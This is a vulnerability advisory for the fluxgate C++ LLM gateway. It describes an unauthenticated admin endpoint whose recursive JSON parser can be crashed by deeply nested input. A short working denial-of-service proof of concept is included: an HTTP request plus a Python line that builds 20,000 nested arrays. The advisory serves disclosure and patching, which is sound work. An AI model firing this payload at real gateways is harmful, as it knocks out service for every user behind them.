# Frank1E666/fluxgate — unauthenticated deeply nested JSON causes unbounded recursion and stack exhaustion in admin config parser (CWE-674)

**Date:** 2026-12-17
**Target:** Frank1E666/fluxgate, `src/config/json_value.cpp` (`JsonParser::ParseValue` / `JsonParser::ParseArray`) and `src/gateway/gateway_server.cpp` (`GatewayServer::HandleAdminEndpoint`), `main` at commit `e932f9a064097fd02368dfe13b4dee0a24435558` (2026-12-07)
**Reporter:** Xinyu.Su — Information Engineering University, Zhengzhou, China (xinyu.su@zut.edu.cn)
**Status:** Reported upstream as issue #1 on 2026-12-17 (open, no maintainer response or fix at the time of writing). No CVE, GHSA, or matching prior report found. Advisory materials are being synced to `xy-su17/xinyusu-security-advisories` and the tracking sheet. No MITRE/VulDB CVE request has been submitted yet.

---

## 1. Summary

FluxGate is a C++17 streaming LLM inference gateway with a hand-written HTTP
server, JSON parser, admin REST API, RPC telemetry server and gossip control
plane. The default `fluxgate_server` binary binds `0.0.0.0:8080`
(`src/gateway/main.cpp:67`), and the admin endpoints are dispatched **before**
multi-tenant API-key authentication:

```cpp
// src/gateway/gateway_server.cpp:817-837  GatewayServer::OnClientMessage()
auto res = session->parser.Parse(buf);
...
const HttpRequest& req = session->parser.request();
if (HandleAdminEndpoint(conn, req)) {   // :830 — no auth check
  session->parser.Reset();
  continue;
}
HandleProxyRequest(session);            // :835 — API-key auth happens here
```

`POST /admin/v1/config` feeds the attacker-controlled HTTP body directly into
the custom JSON parser:

```cpp
// src/gateway/gateway_server.cpp:577-584
if (req.path == "/admin/v1/config" && req.method == "POST") {
  std::string err;
  if (!config_manager_->LoadFromJsonString(req.body, &err)) { ... }
}
```

`JsonParser::ParseValue()` and `JsonParser::ParseArray()` recurse once per
nested container with no depth limit:

```cpp
// src/config/json_value.cpp:70-78
bool JsonParser::ParseValue(JsonValue* out) {
  ...
  if (c == '{') return ParseObject(out);
  if (c == '[') return ParseArray(out);
  ...
}

// src/config/json_value.cpp:249-252
for (;;) {
  JsonValue elem;
  if (!ParseValue(&elem)) return false;   // unbounded recursion
  arr.push_back(std::move(elem));
  ...
}
```

The HTTP request parser accepts bodies up to 16 MiB
(`src/http/http_parser.cpp:136-147`), which is enough for millions of nesting
levels. A small 40 KB body with 20,000 nested arrays is sufficient to exhaust
the default 8 MB thread stack and terminate the whole gateway process with
SIGSEGV. The same crash occurs when the server is started with the shipped
enterprise configuration, where `governance.require_api_key_auth` is `true`,
because the admin endpoint is handled before authentication.

## 2. Affected component

| Item | Value |
|---|---|
| Product | Frank1E666/fluxgate |
| Component | `src/config/json_value.cpp`, `JsonParser::ParseValue()` / `ParseArray()`; reachable via `src/gateway/gateway_server.cpp`, `HandleAdminEndpoint()` |
| Entry point | `POST /admin/v1/config` with a deeply nested JSON body |
| Default listener | `0.0.0.0:8080` (`src/gateway/main.cpp:67`) |
| Authentication | none on admin route; proxy API-key check is bypassed for this path |
| Impact | remote denial of service (entire gateway process termination) |
| CWE | CWE-674 (Uncontrolled Recursion) primary; CWE-306 (Missing Authorization for Critical Function) as the exposure factor |
| CVSS v3.1 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H = 7.5` (High) |

## 3. Root cause

The JSON parser is recursive-descent based and tracks only byte position,
line and column. It does not maintain a nesting-depth counter or reject input
beyond a bounded depth. Each nested array or object consumes another
`ParseValue` / `ParseArray` / `ParseObject` frame pair. Because the body is
attacker-controlled and the HTTP layer allows up to 16 MiB, an unauthenticated
client can choose a depth far beyond the available stack. There is no iterative
parser, depth cap, or exception/signal boundary around `JsonValue::Parse()`.

## 4. Proof of concept

`pocs/poc_deep_json_admin_config.py` starts a server, waits for the listener,
sends a benign `GET /healthz`, then sends:

```http
POST /admin/v1/config HTTP/1.1
Host: 127.0.0.1:18081
Content-Length: 40001
Content-Type: application/json
Connection: close

[[[[... 20,000 levels ... 0 ...]]]]
```

Minimal body construction:

```python
depth = 20000
body = b"[" * depth + b"0" + b"]" * depth
```

Verified results (GCC 13.3, Linux x86-64, commit `e932f9a`):

* Release `-O3`: server exits with `SIGSEGV`, subprocess return code `-11`
  (shell status `139`), no HTTP response. Evidence: `evidence/release-stack-overflow.txt`.
* Debug/ASan+UBSan (`RelWithDebInfo`, `-fsanitize=address,undefined`): server
  aborts with `AddressSanitizer: stack-overflow`; at 5,000 nesting levels
  (10,001-byte body) ASan reports:

```text
ERROR: AddressSanitizer: stack-overflow on address 0x70e08b4bf9b0
    #0 ParseValue  src/config/json_value.cpp:70
    #1 ParseArray  src/config/json_value.cpp:251
    #2 ParseValue  src/config/json_value.cpp:78
    #3 ParseArray  src/config/json_value.cpp:251
    ...
```

Full stack: `evidence/asan-stack-overflow.txt`.
The PoC also succeeds with `--config config/fluxgate.enterprise.json`, whose
`require_api_key_auth` is `true`, confirming the admin path bypasses the API-key
gate.

## 5. Impact

An unauthenticated remote attacker who can reach the gateway HTTP port can
reliably terminate the gateway process with a single moderately sized request.
Because all inference traffic passes through this process, every tenant and
backend served by the gateway loses service until it is restarted. Repeated
attacks keep the service unavailable. No credentials, model files, user
interaction or race conditions are required.

The defect is a deterministic process crash. It does not provide an out-of-bounds
write or a reliable code-execution primitive; it should be classified as a
remote denial of service.

## 6. Fix

1. Enforce a maximum nesting depth in `JsonParser` (for example 64/128) and
   return a parse error when it is exceeded; pass the depth through
   `ParseValue`, `ParseArray` and `ParseObject`.
2. Consider making the parser iterative for container values, or guard against
   pathological depth with an explicit depth budget before recursion.
Example patch shape:

```cpp
bool ParseValue(JsonValue* out, unsigned depth) {
  if (depth > kMaxJsonDepth) { err_ = "JSON nesting too deep"; return false; }
  ...
  if (c == '[') return ParseArray(out, depth + 1);
  if (c == '{') return ParseObject(out, depth + 1);
}
```

3. Independently, require API-key authentication for `/admin/v1/*` routes or
   bind the admin API to a separate loopback-only listener. This is defense in
   depth; the parser must still be hardened because admin endpoints may be
   exposed intentionally.

## 7. Dedup and disclosure notes

* GitHub issue search in `Frank1E666/fluxgate` for `json stack overflow`,
  `nested json` and `denial of service` returned 0 results. The repository had
  no open or closed issues and no GitHub Security Advisories at the time of
  testing.
* Web/CVE search found no CVE or GHSA for this C++ project. An unrelated Rust
  project named `fluxgate` appears in search results; it is a different codebase
  and not relevant.
* Disclosure: the reporter submitted the finding as upstream GitHub issue #1
  (`https://github.com/Frank1E666/fluxgate/issues/1`) on 2026-12-17. The issue
  was open with no comments or fix commit at the time of writing. The advisory
  directory in `xy-su17/xinyusu-security-advisories` is the public technical
  reference. A CVE request has not yet been submitted; MITRE CNA-LR or VulDB can
  be used after the advisory directory is public.
